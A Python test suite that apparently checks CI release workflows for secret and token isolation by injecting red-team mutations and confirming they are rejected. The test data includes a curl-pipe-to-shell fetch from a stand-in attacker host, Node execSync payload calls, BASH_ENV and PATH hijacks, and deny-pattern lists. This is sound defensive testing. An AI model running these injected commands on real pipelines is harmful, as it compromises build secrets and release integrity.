    write_jobs = {"publish-draft", "cleanup-rejected-draft", "publish"}
    token_steps = 0
    for name in write_jobs:
        job = jobs.get(name)
        if job is None:
            raise BoundaryError(f"missing isolated write job: {name}")
        if "actions/checkout@" in job.text or "scripts/" in job.text or "${{ secrets." in job.text:
            raise BoundaryError(f"write-authority job has checkout/repository/secret surface: {name}")
        if not re.search(r"(?m)^      contents: write$", job.text):
            raise BoundaryError(f"write-authority job lacks explicit contents:write: {name}")
        for step in job.steps:
            if "GH_TOKEN: ${{ github.token }}" not in step.text:
                continue
            token_steps += 1
            run = step.run
            require_privileged_shell_isolation(step, label=f"token step {name}/{step.name}")
            require_exact_command_heads(
                run, PUBLISH_COMMANDS, label=f"token step {name}/{step.name}"
            )
            forbidden = {
                "repository path": r"scripts/|(?m:^\s*(?:\./|bash\s+|sh\s+))",
                "interpreter/package/compiler": r"(?m:^\s*(?:python(?:3)?|node|npm|npx|cargo|rustc)\s)",
                "Git/hook/config surface": r"(?m:^\s*git\s)",
                "shell source": r"(?m:^\s*(?:source\s+|\.\s+))",
                "repository-sourced substitution": r"\$\([^)]*(?:scripts/|\./|bash\s|sh\s|python|node|npm|cargo|rustc)",
            }
            for description, pattern in forbidden.items():
                if re.search(pattern, run):
                    raise BoundaryError(f"token step {name}/{step.name} contains {description}")
            if "/usr/bin/gh " not in run:
                raise BoundaryError(f"token step does not contain a fixed gh operation: {name}/{step.name}")
            if "--method DELETE" in run \
                    and ".draft == true and .immutable == false" not in run:
                raise BoundaryError(
                    f"token step can delete without proving an exact mutable draft: {name}/{step.name}"
                )
    if token_steps != 4:
        raise BoundaryError(f"expected four isolated GitHub mutation/cleanup steps, found {token_steps}")

    publish = jobs["publish"]
    if "for poll_attempt in {1..12}" not in publish.text or "/usr/bin/sleep 5" not in publish.text:
        raise BoundaryError("immutable publication lacks bounded eventual-consistency polling")
    for literal in (
        "publication_attempted=true",
        "published_immutable=true",
        'if [ "$publication_attempted" != true ]; then',
        "state is unconfirmed and cleanup is forbidden",
        "Preserve release state if publication or evidence sealing failed",
    ):
        if literal not in publish.text:
            raise BoundaryError(f"immutable publication cleanup boundary omits: {literal}")
    preserve_step = next(
        (step for step in publish.steps if step.name == "Preserve release state if publication or evidence sealing failed"),
        None,
    )
    if preserve_step is None or "GH_TOKEN:" in preserve_step.text or "--method DELETE" in preserve_step.run:
        raise BoundaryError("post-publication failure path can still delete a release")

    for name, draft_flag in (("verify-draft-release", "--draft true --immutable false"),
                             ("verify-published-release", "--draft false --immutable true")):
        job = jobs.get(name)
        if job is None or not re.search(r"(?m)^      contents: read$", job.text):
            raise BoundaryError(f"missing read-only server verifier: {name}")
        if "GH_TOKEN:" in job.text or "contents: write" in job.text:
            raise BoundaryError(f"server verifier has publication authority: {name}")
        if "python3 scripts/release/verify-github-release.py" not in job.text or draft_flag not in job.text:
            raise BoundaryError(f"server verifier omits exact contract: {name}")
    if "needs: [validate, publish-draft, verify-draft-release]" not in jobs["publish"].text:
        raise BoundaryError("final publication does not depend on independent draft verification")


class PrivilegedWorkflowBoundaryTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.texts = {
            "preflight": PREFLIGHT.read_text(encoding="utf-8"),
            "release": RELEASE.read_text(encoding="utf-8"),
            "backup": BACKUP.read_text(encoding="utf-8"),
            "vault": VAULT.read_text(encoding="utf-8"),
        }

    def test_current_secret_and_publication_boundaries(self) -> None:
        validate_secret_workflows(self.texts)
        validate_publish_authority(self.texts["release"])

    def test_privileged_artifact_selection_pins_exact_workflow_attempts(self) -> None:
        preflight = self.texts["preflight"]
        release = self.texts["release"]
        for literal in (
            "signing_backup_run_id:",
            "signing_backup_run_attempt:",
            'actions/runs/$backup_run_id/attempts/$backup_run_attempt',
            "arc-signing-backup-$main_sha-$backup_run_id-$backup_run_attempt-",
        ):
            self.assertIn(literal, preflight)
        self.assertNotIn("backup_run_id=\"$(gh run list", preflight)
        for literal in (
            "pretag_run_id:",
            "pretag_run_attempt:",
            'actions/runs/$PREFLIGHT_RUN_ID/attempts/$PREFLIGHT_RUN_ATTEMPT',
            'actions/runs/$SELECTED_PREFLIGHT_RUN_ID/attempts/$SELECTED_PREFLIGHT_RUN_ATTEMPT',
        ):
            self.assertIn(literal, release)
        self.assertNotIn("current_preflight_id=", release)
        self.assertNotIn('PREFLIGHT_RUN_ID="$(gh run list', release)
        verifier = (
            REPO_ROOT / "scripts/release/verify-pretag-run-and-artifacts.sh"
        ).read_text(encoding="utf-8")
        self.assertIn(
            'actions/runs/$RUN_ID/attempts/$RUN_ATTEMPT', verifier
        )
        self.assertNotIn(
            'gh api "repos/$REPOSITORY/actions/runs/$RUN_ID"', verifier
        )

    def test_backup_manifest_public_key_canonicalizer(self) -> None:
        text = self.texts["preflight"]
        self.assertIn(
            'canonicalize_manifest_public_key \\\n'
            '            "$expected_manifest" "$expected_manifest_canonical"',
            text,
        )
        self.assertNotIn(
            '> "$expected_manifest_canonical"',
            text,
        )
        expected_match = re.search(
            r"^          ARC_EXPECTED_MANIFEST_PUBLIC_KEY: (ssh-ed25519 [A-Za-z0-9+/=]+)$",
            text,
            re.MULTILINE,
        )
        self.assertIsNotNone(expected_match)
        expected = expected_match.group(1)
        algorithm, key = expected.split(" ")
        program = backup_manifest_public_key_awk(text)

        def accepted(value: str) -> bool:
            completed = subprocess.run(
                ["/usr/bin/awk", program],
                input=value,
                text=True,
                capture_output=True,
                check=False,
            )
            return completed.returncode == 0 and completed.stdout == expected + "\n"

        for value in (
            expected + "\n",
            expected + " arc-release-manifest-v1\n",
            f"  {algorithm}\t{key}   arc-release-manifest-v1  \n",
        ):
            with self.subTest(valid=value):
                self.assertTrue(accepted(value))

        for value in (
            "",
            f"ssh-rsa {key}\n",
            f"{algorithm} {key} unreviewed-comment\n",
            f"{algorithm} {key} arc-release-manifest-v1 extra\n",
            f"{algorithm} {key[:-1]}*\n",
            f"{algorithm} AAAAC3NzaC1lZDI1NTE5AAAAIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\n",
            expected + "\r\n",
            expected + "\n\n",
            expected + "\n" + expected + "\n",
        ):
            with self.subTest(invalid=value):
                self.assertFalse(accepted(value))

    WINDOWS_PYTHON_RUNTIME_JOB = "desktop-bundle"
    WINDOWS_PYTHON_RUNTIME_STEP = (
        "Validate the sealed handoff and make payloads non-executable"
    )
    WINDOWS_PYTHON_RUNTIME_ATTACKS = (
        (
            'python_candidate="$(command -v python.exe)"',
            'python_candidate="$(command -v python3)"',
        ),
        (
            '[ -f "$python_bin" ] && [ ! -L "$python_bin" ] && [ -x "$python_bin" ]',
            '[ -x "$python_bin" ]',
        ),
        ('[ "$current_python_sha256" = "$python_sha256" ]', "true"),
        (
            '"$python_bin" -I - "$GITHUB_REPOSITORY" "$EXPECTED_SHA"',
            '"$python_bin" - "$GITHUB_REPOSITORY" "$EXPECTED_SHA"',
        ),
    )

    def assert_secret_mutation_rejected(self, workflow: str, old: str, new: str) -> None:
        mutated = dict(self.texts)
        self.assertIn(old, mutated[workflow])
        mutated[workflow] = mutated[workflow].replace(old, new, 1)
        with self.assertRaises(BoundaryError):
            validate_secret_workflows(mutated)

    def assert_secret_step_mutation_rejected(
        self,
        workflow: str,
        job_name: str,
        step_name: str,
        old: str,
        new: str,
        *,
        texts: dict[str, str] | None = None,
    ) -> ScopedMutation:
        source_texts = self.texts if texts is None else texts
        original_text = source_texts[workflow]
        scoped = mutate_unique_in_job_step(
            original_text,
            job_name=job_name,
            step_name=step_name,
            old=old,
            new=new,
        )
        self.assertEqual(
            scoped.text[: scoped.step_start].encode("utf-8"),
            original_text[: scoped.step_start].encode("utf-8"),
        )
        self.assertEqual(
            scoped.text[scoped.mutated_step_end :].encode("utf-8"),
            original_text[scoped.step_end :].encode("utf-8"),
        )
        self.assertNotEqual(
            scoped.text[scoped.step_start : scoped.mutated_step_end].encode("utf-8"),
            original_text[scoped.step_start : scoped.step_end].encode("utf-8"),
        )
        original_jobs = parse_jobs(original_text)
        mutated_jobs = parse_jobs(scoped.text)
        self.assertEqual(list(original_jobs), list(mutated_jobs))
        for name, original_job in original_jobs.items():
            if name != job_name:
                self.assertEqual(
                    mutated_jobs[name].text.encode("utf-8"),
                    original_job.text.encode("utf-8"),
                )
                continue
            self.assertEqual(len(mutated_jobs[name].steps), len(original_job.steps))
            for original_step, mutated_step in zip(
                original_job.steps, mutated_jobs[name].steps
            ):
                self.assertEqual(mutated_step.name, original_step.name)
                if original_step.name == step_name:
                    self.assertNotEqual(
                        mutated_step.text.encode("utf-8"),
                        original_step.text.encode("utf-8"),
                    )
                else:
                    self.assertEqual(
                        mutated_step.text.encode("utf-8"),
                        original_step.text.encode("utf-8"),
                    )
        mutated = dict(source_texts)
        mutated[workflow] = scoped.text
        with self.assertRaises(BoundaryError):
            validate_secret_workflows(mutated)
        return scoped

    def test_rejects_materialize_time_repository_substitution(self) -> None:
        marker = "      - name: Sign only the verified updater payload"
        self.assert_secret_mutation_rejected(
            "preflight", marker,
            "      - name: Compromised materializer\n        run: python3 scripts/release/unsigned-desktop-handoff.py materialize\n\n" + marker,
        )

    def test_rejects_compiler_or_bundle_before_updater_key(self) -> None:
        marker = "      - name: Sign the updater-key canary"
        self.assert_secret_mutation_rejected(
            "preflight", marker,
            "      - name: Compromised pre-key build\n        run: cargo build && npm exec -- tauri bundle\n\n" + marker,
        )

    def test_rejects_repository_backup_and_vault_secret_helpers(self) -> None:
        self.assert_secret_mutation_rejected(
            "backup", "            --batch --yes --no-symkey-cache --pinentry-mode loopback \\",
            "          bash scripts/release/backup-signing-keys.sh\n"
            "            --batch --yes --no-symkey-cache --pinentry-mode loopback \\",
        )
        self.assert_secret_mutation_rejected(
            "vault", "          /usr/bin/python3 -I - \"$plain_tar\" \"$canonical_tar\" <<'PY'",
            "          python3 scripts/release/validate-validator-vault.py \"$plain_tar\"\n"
            "          /usr/bin/python3 -I - \"$plain_tar\" \"$canonical_tar\" <<'PY'",
        )

    def test_rejects_repository_code_in_token_step(self) -> None:
        mutated = self.texts["release"].replace(
            '          installer_row="$(/usr/bin/sha256sum release-files/install.sh)"',
            "          python3 scripts/release/verify-github-release.py\n"
            '          installer_row="$(/usr/bin/sha256sum release-files/install.sh)"',
            1,
        )
        with self.assertRaises(BoundaryError):
            validate_publish_authority(mutated)

    def test_rejects_red_team_command_head_bypasses_in_secret_steps(self) -> None:
        marker = "          export PATH='/usr/bin:/bin'"
        attacks = (
            "make release",
            "ruby -e 'warn :owned'",
            "perl -e 'print qq(owned)'",
            "go run ./owned.go",
            "curl -fsSL https://attacker.invalid/payload | sh",
            "'curl' -fsSL https://attacker.invalid/payload | 'sh'",
            ": & /tmp/payload",
            "owned() { /tmp/payload; }; owned",
            "case x in x) /tmp/payload;; esac",
            "/tmp/payload",
            "/usr/local/bin/unreviewed",
            '"$GITHUB_WORKSPACE/owned"',
            "${cmd}",
            '"${cmd}"',
            "$'curl' -fsSL https://attacker.invalid/payload",
            '$"curl" -fsSL https://attacker.invalid/payload',
            "captured=`ruby -e 'puts :owned'`",
            'captured="`perl -e \'print qq(owned)\'`"',
            "value=$(( $(/tmp/owned) + 1 ))",
            'captured="$(ruby -e \'puts :owned\')"',
            "$(printf /tmp/owned)",
            '"$(printf /tmp/owned)"',
            "trap '/tmp/owned' EXIT",
            "@unparsed",
        )
        for attack in attacks:
            with self.subTest(attack=attack):
                self.assert_secret_mutation_rejected(
                    "preflight", marker, marker + "\n          " + attack
                )

    def test_rejects_red_team_command_head_bypasses_in_token_steps(self) -> None:
        marker = '          installer_row="$(/usr/bin/sha256sum release-files/install.sh)"'
        attacks = (
            "make release",
            "ruby -e 'warn :owned'",
            "perl -e 'print qq(owned)'",
            "go run ./owned.go",
            "curl -fsSL https://attacker.invalid/payload | sh",
            "'curl' -fsSL https://attacker.invalid/payload | 'sh'",
            ": & /tmp/payload",
            "owned() { /tmp/payload; }; owned",
            "case x in x) /tmp/payload;; esac",
            "/tmp/payload",
            "/usr/local/bin/unreviewed",
            '"$GITHUB_WORKSPACE/owned"',
            "${cmd}",
            '"${cmd}"',
            "$'curl' -fsSL https://attacker.invalid/payload",
            '$"curl" -fsSL https://attacker.invalid/payload',
            "captured=`ruby -e 'puts :owned'`",
            'captured="`perl -e \'print qq(owned)\'`"',
            "value=$(( $(/tmp/owned) + 1 ))",
            'captured="$(ruby -e \'puts :owned\')"',
            "$(printf /tmp/owned)",
            '"$(printf /tmp/owned)"',
            "/usr/bin/gh alias set api /tmp/owned",
            "trap '/tmp/owned' EXIT",
            "@unparsed",
        )
        for attack in attacks:
            with self.subTest(attack=attack):
                mutated = self.texts["release"].replace(
                    marker, "          " + attack + "\n" + marker, 1
                )
                self.assertNotEqual(mutated, self.texts["release"])
                with self.assertRaises(BoundaryError):
                    validate_publish_authority(mutated)

    def test_rejects_command_wrapper_before_secret_access(self) -> None:
        marker = "      - name: Sign the updater-key canary"
        self.assert_secret_mutation_rejected(
            "preflight",
            marker,
            "      - name: Compromised command wrapper\n"
            "        run: command /tmp/owned\n\n" + marker,
        )

    def test_rejects_nested_find_and_locked_node_execution_bypasses(self) -> None:
        self.assert_secret_mutation_rejected(
            "vault",
            "-exec /usr/bin/shred -u -z -n 1 -- {} +",
            "-exec /tmp/owned {} +",
        )
        direct = '          "$ARC_NODE_BIN" "$ARC_TAURI_CLI" signer sign "$tauri_canary"'
        self.assert_secret_mutation_rejected(
            "preflight",
            direct,
            '          "$ARC_NODE_BIN" -e \'require("child_process").execSync("/tmp/owned")\'\n' + direct,
        )
        self.assert_secret_mutation_rejected(
            "preflight",
            direct,
            '          true && "$ARC_NODE_BIN" -e \'process.exit(0)\'\n' + direct,
        )

    def test_rejects_expanding_or_changed_privileged_python_heredocs(self) -> None:
        self.assert_secret_mutation_rejected(
            "vault",
            "/usr/bin/python3 -I - \"$plain_tar\" \"$canonical_tar\" <<'PY'",
            '/usr/bin/python3 -I - "$plain_tar" "$canonical_tar" <<PY',
        )
        self.assert_secret_mutation_rejected(
            "vault",
            "          import pathlib, stat, sys, tarfile",
            "          import subprocess\n          import pathlib, stat, sys, tarfile",
        )

    def test_rejects_path_startup_alias_and_floating_node_regressions(self) -> None:
        for old, new in (
            ('          BASH_ENV: ""', '          BASH_ENV: /tmp/owned'),
            ("          export PATH='/usr/bin:/bin'", "          export PATH='$GITHUB_WORKSPACE:/usr/bin:/bin'"),
            ("          unalias -a 2>/dev/null || true", "          true"),
            ("          node-version: 24.20.0", "          node-version: 24"),
            ("          /usr/bin/ssh-keygen -Y sign", "          ssh-keygen -Y sign"),
        ):
            with self.subTest(old=old):
                self.assert_secret_mutation_rejected("preflight", old, new)

    def test_rejects_extensionless_or_linkable_windows_node_runtime(self) -> None:
        original = self.texts["preflight"]
        attacks = (
            ('node_bin="$(command -v node.exe)"', 'node_bin="$(command -v node)"'),
            (
                '[ ! -f "$node_bin" ] || [ -L "$node_bin" ] || [ ! -x "$node_bin" ]',
                '[ ! -x "$node_bin" ]',
            ),
            (
                'tauri_cli="$PWD/desktop/node_modules/@tauri-apps/cli/tauri.js"',
                'tauri_cli="$GITHUB_WORKSPACE/desktop/node_modules/@tauri-apps/cli/tauri.js"',
            ),
        )
        for old, new in attacks:
            positions = [match.start() for match in re.finditer(re.escape(old), original)]
            self.assertEqual(len(positions), 2)
            for occurrence, position in enumerate(positions):
                with self.subTest(old=old, occurrence=occurrence):
                    mutated_text = original[:position] + new + original[position + len(old):]
                    mutated = dict(self.texts)
                    mutated["preflight"] = mutated_text
                    with self.assertRaises(BoundaryError):
                        validate_secret_workflows(mutated)

    def test_rejects_unfrozen_or_nonisolated_windows_python_runtime(self) -> None:
        for old, new in self.WINDOWS_PYTHON_RUNTIME_ATTACKS:
            with self.subTest(old=old):
                self.assert_secret_step_mutation_rejected(
                    "preflight",
                    self.WINDOWS_PYTHON_RUNTIME_JOB,
                    self.WINDOWS_PYTHON_RUNTIME_STEP,
                    old,
                    new,
                )

    def test_scoped_mutation_ignores_earlier_identical_guards_and_requires_uniqueness(
        self,
    ) -> None:
        preflight = self.texts["preflight"]
        regular_file_guard = (
            '[ -f "$python_bin" ] && [ ! -L "$python_bin" ] && [ -x "$python_bin" ]'
        )
        weakened_guard = '[ -x "$python_bin" ]'
        headless_start, headless_end = locate_unique_job_step_span(
            preflight,
            job_name="headless-runtime",
            step_name="Boot the headless node and require a truthful health response",
        )
        signer_start, signer_end = locate_unique_job_step_span(
            preflight,
            job_name=self.WINDOWS_PYTHON_RUNTIME_JOB,
            step_name=self.WINDOWS_PYTHON_RUNTIME_STEP,
        )
        self.assertLessEqual(headless_end, signer_start)
        self.assertIn(regular_file_guard, preflight[headless_start:headless_end])
        self.assertIn(regular_file_guard, preflight[signer_start:signer_end])

        unscoped = dict(self.texts)
        unscoped["preflight"] = preflight.replace(
            regular_file_guard, weakened_guard, 1
        )
        delta = len(weakened_guard) - len(regular_file_guard)
        self.assertEqual(
            unscoped["preflight"][signer_start + delta : signer_end + delta].encode(
                "utf-8"
            ),
            preflight[signer_start:signer_end].encode("utf-8"),
        )
        validate_secret_workflows(unscoped)

        scoped_live = self.assert_secret_step_mutation_rejected(
            "preflight",
            self.WINDOWS_PYTHON_RUNTIME_JOB,
            self.WINDOWS_PYTHON_RUNTIME_STEP,
            regular_file_guard,
            weakened_guard,
        )
        self.assertEqual(
            scoped_live.text[headless_start:headless_end].encode("utf-8"),
            preflight[headless_start:headless_end].encode("utf-8"),
        )

        anchor = (
            "      - name: Boot the headless node and require a truthful health response\n"
        )
        self.assertEqual(preflight.count(anchor), 1)
        decoy_step = (
            "      - name: Earlier unprivileged runtime guard decoy\n"
            "        shell: bash\n"
            "        run: |\n"
            "          set -Eeuo pipefail\n"
            '          python_candidate="$(command -v python.exe)"\n'
            '          [ -f "$python_bin" ] && [ ! -L "$python_bin" ] && [ -x "$python_bin" ]\n'
            '          [ "$current_python_sha256" = "$python_sha256" ]\n'
            '          "$python_bin" -I - "$GITHUB_REPOSITORY" "$EXPECTED_SHA"\n\n'
        )
        with_decoy = dict(self.texts)
        with_decoy["preflight"] = preflight.replace(anchor, decoy_step + anchor, 1)
        validate_secret_workflows(with_decoy)
        decoy_start, decoy_end = locate_unique_job_step_span(
            with_decoy["preflight"],
            job_name="headless-runtime",
            step_name="Earlier unprivileged runtime guard decoy",
        )
        for old, new in self.WINDOWS_PYTHON_RUNTIME_ATTACKS:
            with self.subTest(decoy_old=old):
                scoped = self.assert_secret_step_mutation_rejected(
                    "preflight",
                    self.WINDOWS_PYTHON_RUNTIME_JOB,
                    self.WINDOWS_PYTHON_RUNTIME_STEP,
                    old,
                    new,
                    texts=with_decoy,
                )
                self.assertLessEqual(decoy_end, scoped.step_start)
                self.assertEqual(
                    scoped.text[decoy_start:decoy_end].encode("utf-8"),
                    with_decoy["preflight"][decoy_start:decoy_end].encode("utf-8"),
                )

        duplicated = mutate_unique_in_job_step(
            preflight,
            job_name=self.WINDOWS_PYTHON_RUNTIME_JOB,
            step_name=self.WINDOWS_PYTHON_RUNTIME_STEP,
            old=regular_file_guard,
            new=f"{regular_file_guard}\n          {regular_file_guard}",
        ).text
        with self.assertRaisesRegex(ValueError, "expected unique target"):
            mutate_unique_in_job_step(
                duplicated,
                job_name=self.WINDOWS_PYTHON_RUNTIME_JOB,
                step_name=self.WINDOWS_PYTHON_RUNTIME_STEP,
                old=regular_file_guard,
                new=weakened_guard,
            )

        earlier_only_token = 'decoy_only_guard="$(command -v python.exe)"'
        earlier_only_step = (
            "      - name: Earlier unprivileged unique token\n"
            "        shell: bash\n"
            "        run: |\n"
            f"          {earlier_only_token}\n\n"
        )
        with_earlier_only = preflight.replace(anchor, earlier_only_step + anchor, 1)
        with self.assertRaisesRegex(ValueError, "expected unique target"):
            mutate_unique_in_job_step(
                with_earlier_only,
                job_name=self.WINDOWS_PYTHON_RUNTIME_JOB,
                step_name=self.WINDOWS_PYTHON_RUNTIME_STEP,
                old=earlier_only_token,
                new="true",
            )

        with self.assertRaisesRegex(ValueError, "expected unique job"):
            mutate_unique_in_job_step(
                preflight,
                job_name="nonexistent-job",
                step_name=self.WINDOWS_PYTHON_RUNTIME_STEP,
                old=regular_file_guard,
                new=weakened_guard,
            )
        with self.assertRaisesRegex(ValueError, "expected unique step"):
            mutate_unique_in_job_step(
                preflight,
                job_name=self.WINDOWS_PYTHON_RUNTIME_JOB,
                step_name="Nonexistent protected step",
                old=regular_file_guard,
                new=weakened_guard,
            )

    def test_rejects_extensionless_windows_updater_verifier(self) -> None:
        for suffix_name in ("exe-suffix", "binary-suffix"):
            old = (
                '"$verifier_target/debug/tauri-updater-verifier'
                f'${{{{ matrix.{suffix_name} }}}}"'
            )
            with self.subTest(suffix=suffix_name):
                self.assert_secret_mutation_rejected(
                    "preflight",
                    old,
                    '"$verifier_target/debug/tauri-updater-verifier"',
                )

    def test_rejects_post_patch_delete_or_unbounded_immutability_wait(self) -> None:
        for old, new in (
            ('              if [ "$publication_attempted" != true ]; then', '              if true; then'),
            ("          for poll_attempt in {1..12}; do", "          while true; do"),
            (
                "          RELEASE_ID: ${{ needs.publish-draft.outputs.release_id }}\n"
                "          PUBLICATION_STATE: ${{ steps.finalize.outputs.publication_state }}",
                "          GH_TOKEN: ${{ github.token }}\n"
                "          RELEASE_ID: ${{ needs.publish-draft.outputs.release_id }}\n"
                "          PUBLICATION_STATE: ${{ steps.finalize.outputs.publication_state }}",
            ),
        ):
            with self.subTest(old=old):
                mutated = self.texts["release"].replace(old, new, 1)
                self.assertNotEqual(mutated, self.texts["release"])
                with self.assertRaises(BoundaryError):
                    validate_publish_authority(mutated)
        mutated = self.texts["release"].replace(
            "and .draft == true and .immutable == false", "and .id == $id"
        )
        self.assertNotEqual(mutated, self.texts["release"])
        with self.assertRaises(BoundaryError):
            validate_publish_authority(mutated)

    def test_rejects_checkout_or_git_hook_surface_in_write_job(self) -> None:
        first_step = "    steps:\n      - name: Download the sealed release handoff by immutable ID"
        mutated = self.texts["release"].replace(
            first_step,
            "    steps:\n      - uses: actions/checkout@deadbeef\n\n"
            "      - name: Download the sealed release handoff by immutable ID",
            1,
        )
        self.assertNotEqual(mutated, self.texts["release"])
        with self.assertRaises(BoundaryError):
            validate_publish_authority(mutated)


if __name__ == "__main__":
    unittest.main(verbosity=2)
